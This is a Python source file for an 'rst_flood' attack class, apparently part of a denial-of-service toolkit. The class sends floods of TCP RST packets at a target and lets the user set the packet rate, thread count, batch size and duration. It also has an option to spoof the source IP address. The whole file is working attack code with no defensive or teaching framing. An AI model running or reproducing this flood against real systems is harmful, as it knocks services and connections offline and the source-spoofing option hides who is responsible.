from typing import Any

from attack.base import BaseAttacker
from engines.packet import make_job, resolve_ipv4, run_job
from engines.packet.runner import split_target


class RSTFloodAttack(BaseAttacker):
    name = "rst_flood"
    description = "TCP RST flood using pre-built raw frames and sendmmsg batches"

    async def run(
        self,
        target: str = "",
        port: int = 80,
        rate: int = 1000,
        threads: int = 10,
        spoof: bool = False,
        source_ip: str | None = None,
        batch: int = 0,
        pool_size: int = 16384,
        max_packets: int = 0,
        max_requests: int = 0,
        duration: float = 0.0,
        **kwargs: Any,
    ) -> None:
        host, resolved_port = split_target(target, 80)
        job = make_job(
            vector="rst",
            target_ip=resolve_ipv4(host),
            port=port or resolved_port,
            rate=rate,
            workers=threads,
            batch=batch,
            spoof=spoof,
            source_ip=source_ip,
            pool_size=pool_size,
            max_packets=max_packets or max_requests,
            duration=duration,
        )
        await run_job(self.session, job)
